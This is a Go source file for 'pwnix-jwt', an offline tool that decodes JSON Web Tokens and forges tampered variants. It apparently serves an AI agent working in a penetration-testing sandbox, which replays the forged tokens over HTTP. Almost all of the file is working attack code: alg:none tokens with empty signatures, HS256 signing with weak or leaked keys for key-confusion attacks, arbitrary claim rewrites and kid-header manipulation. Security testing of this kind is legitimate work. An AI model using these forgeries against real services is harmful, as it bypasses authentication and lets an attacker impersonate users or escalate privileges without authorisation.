// Command pwnix-jwt is an offline JWT inspection and forging tool for the
// pwnix sandbox. It performs no network I/O: it decodes a token and/or emits a
// tampered variant for the classic JWT attacks (alg:none, HS256 key confusion
// against a known/leaked key, weak-secret HMAC, kid manipulation, claim
// rewrites). The forged token is printed for the agent to replay with
// http_request. One JSON object on stdout; non-zero exit only on bad input.
package main

import (
	"crypto/hmac"
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"os"
	"strings"
)

const (
	maxTokenLen  = 16384
	maxSecretLen = 8192
	maxSetClaims = 32
)

type setList []string

func (s *setList) String() string { return strings.Join(*s, ",") }
func (s *setList) Set(v string) error {
	*s = append(*s, v)
	return nil
}

type output struct {
	Header  map[string]any `json:"header"`
	Payload map[string]any `json:"payload"`
	Token   string         `json:"token,omitempty"`
	Note    string         `json:"note,omitempty"`
}

func main() { os.Exit(run(os.Args[1:], os.Stdout, os.Stderr)) }

func run(args []string, stdout, stderr io.Writer) int {
	fs := flag.NewFlagSet("pwnix-jwt", flag.ContinueOnError)
	fs.SetOutput(stderr)
	token := fs.String("token", "", "source JWT to decode or re-forge")
	op := fs.String("op", "decode", "operation: decode or forge")
	alg := fs.String("alg", "none", "forge signing alg: none or HS256")
	secret := fs.String("secret", "", "HS256 secret (or a leaked/public key for key confusion)")
	kid := fs.String("kid", "", "set the kid header (empty = leave unchanged)")
	kidSet := false
	var sets setList
	fs.Var(&sets, "set", "claim override 'name=value' (value JSON-parsed, else string); repeatable")
	if err := fs.Parse(args); err != nil {
		if errors.Is(err, flag.ErrHelp) {
			return 0
		}
		return 1
	}
	fs.Visit(func(f *flag.Flag) {
		if f.Name == "kid" {
			kidSet = true
		}
	})
	if len(*token) > maxTokenLen {
		fmt.Fprintf(stderr, "pwnix-jwt: -token exceeds %d bytes\n", maxTokenLen)
		return 1
	}
	if len(*secret) > maxSecretLen {
		fmt.Fprintf(stderr, "pwnix-jwt: -secret exceeds %d bytes\n", maxSecretLen)
		return 1
	}
	if len(sets) > maxSetClaims {
		fmt.Fprintf(stderr, "pwnix-jwt: too many -set claims (max %d)\n", maxSetClaims)
		return 1
	}

	var header, payload map[string]any
	if strings.TrimSpace(*token) != "" {
		h, p, err := decode(*token)
		if err != nil {
			fmt.Fprintf(stderr, "pwnix-jwt: decode: %v\n", err)
			return 1
		}
		header, payload = h, p
	} else {
		header = map[string]any{"typ": "JWT"}
		payload = map[string]any{}
	}

	out := output{Header: header, Payload: payload}

	switch *op {
	case "decode":
		// header+payload only.
	case "forge":
		for _, kv := range sets {
			i := strings.IndexByte(kv, '=')
			if i <= 0 {
				fmt.Fprintf(stderr, "pwnix-jwt: -set %q must be name=value\n", kv)
				return 1
			}
			name, rawVal := kv[:i], kv[i+1:]
			var v any
			if err := json.Unmarshal([]byte(rawVal), &v); err != nil {
				v = rawVal // not valid JSON: treat as string
			}
			payload[name] = v
		}
		if kidSet {
			header["kid"] = *kid
		}
		tok, note, err := forge(header, payload, *alg, *secret)
		if err != nil {
			fmt.Fprintf(stderr, "pwnix-jwt: forge: %v\n", err)
			return 1
		}
		out.Token = tok
		out.Note = note
	default:
		fmt.Fprintf(stderr, "pwnix-jwt: -op must be decode or forge; got %q\n", *op)
		return 1
	}

	enc := json.NewEncoder(stdout)
	enc.SetEscapeHTML(false)
	if err := enc.Encode(out); err != nil {
		fmt.Fprintf(stderr, "pwnix-jwt: write output: %v\n", err)
		return 1
	}
	return 0
}

func decode(token string) (map[string]any, map[string]any, error) {
	parts := strings.Split(token, ".")
	if len(parts) < 2 {
		return nil, nil, errors.New("token must have at least header.payload")
	}
	header, err := decodeSegment(parts[0])
	if err != nil {
		return nil, nil, fmt.Errorf("header: %w", err)
	}
	payload, err := decodeSegment(parts[1])
	if err != nil {
		return nil, nil, fmt.Errorf("payload: %w", err)
	}
	return header, payload, nil
}

func decodeSegment(seg string) (map[string]any, error) {
	raw, err := base64.RawURLEncoding.DecodeString(strings.TrimRight(seg, "="))
	if err != nil {
		return nil, fmt.Errorf("base64url: %w", err)
	}
	var m map[string]any
	if err := json.Unmarshal(raw, &m); err != nil {
		return nil, fmt.Errorf("json: %w", err)
	}
	return m, nil
}

// forge builds a token from header/payload under the chosen algorithm.
func forge(header, payload map[string]any, alg, secret string) (string, string, error) {
	switch alg {
	case "none":
		header["alg"] = "none"
		signing, err := signingInput(header, payload)
		if err != nil {
			return "", "", err
		}
		// alg:none tokens carry an empty signature.
		return signing + ".", "alg:none — empty signature; tests servers that trust the header alg", nil
	case "HS256":
		if secret == "" {
			return "", "", errors.New("HS256 forge requires -secret (the HMAC key or a leaked/public key for key confusion)")
		}
		header["alg"] = "HS256"
		signing, err := signingInput(header, payload)
		if err != nil {
			return "", "", err
		}
		mac := hmac.New(sha256.New, []byte(secret))
		mac.Write([]byte(signing))
		sig := base64.RawURLEncoding.EncodeToString(mac.Sum(nil))
		return signing + "." + sig, "HS256 signed with provided secret (weak-secret or RS256->HS256 key confusion)", nil
	default:
		return "", "", fmt.Errorf("alg must be none or HS256; got %q", alg)
	}
}

func signingInput(header, payload map[string]any) (string, error) {
	hb, err := json.Marshal(header)
	if err != nil {
		return "", fmt.Errorf("marshal header: %w", err)
	}
	pb, err := json.Marshal(payload)
	if err != nil {
		return "", fmt.Errorf("marshal payload: %w", err)
	}
	return base64.RawURLEncoding.EncodeToString(hb) + "." + base64.RawURLEncoding.EncodeToString(pb), nil
}
